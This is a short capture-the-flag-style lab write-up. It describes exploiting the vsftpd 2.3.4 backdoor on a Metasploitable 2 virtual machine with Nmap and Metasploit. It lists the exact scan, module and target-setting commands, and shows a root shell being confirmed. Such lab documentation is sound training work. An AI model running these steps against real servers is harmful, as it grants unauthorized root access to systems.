Metasploitable 2 Exploitation Lab: VSFTPD v2.3.4 Backdoor

1. Project Overview

This project demonstrates a successful penetration testing exercise conducted in a controlled virtual environment. The objective was to identify and exploit a known vulnerability in the vsftpd 2.3.4 service running on a Metasploitable 2 target machine using Kali Linux and the Metasploit Framework.


2. Lab Setup & Networking

To ensure a secure testing environment, a virtual network was configured using Oracle VM VirtualBox.

    Attacker Machine: Kali Linux (2025.2)

    Target Machine: Metasploitable 2 (Linux-based)

    Network Configuration: Host-Only Adapter (vboxnet0)

    Static IP Assignment:

        Kali Linux: 192.168.56.10

        Metasploitable 2: 192.168.56.11


3. Phase 1: Reconnaissance (Scanning)

  The first step involved scanning the target to identify open ports and services using Nmap.

   Command:
   Bash

   nmap -sV 192.168.56.11

   Key Finding:
The scan revealed that Port 21 was open, running vsftpd 2.3.4. This specific version is known to contain a malicious backdoor.


4. Phase 2: Exploitation

Using the Metasploit Framework, the backdoor was exploited to gain unauthorized access to the target system.

Steps:

    Launch Metasploit: msfconsole

    Search for Exploit: search vsftpd

    Select Exploit: use exploit/unix/ftp/vsftpd_234_backdoor

    Set Target IP: set RHOSTS 192.168.56.11

    Execute: exploit

Result:
The exploit was successful, providing a Root Shell on the target machine.


5. Post-Exploitation Verification

Once the session was opened, the following commands were used to verify access:

    whoami → Returned root

    hostname → Returned metasploitable

6. Conclusion

This lab highlights the critical importance of keeping software updated. The vsftpd 2.3.4 vulnerability allows an attacker to gain full administrative control over a server instantly.

    Disclaimer: This project was created for educational purposes and ethical hacking practice only. Unauthorized hacking is illegal.New Folder
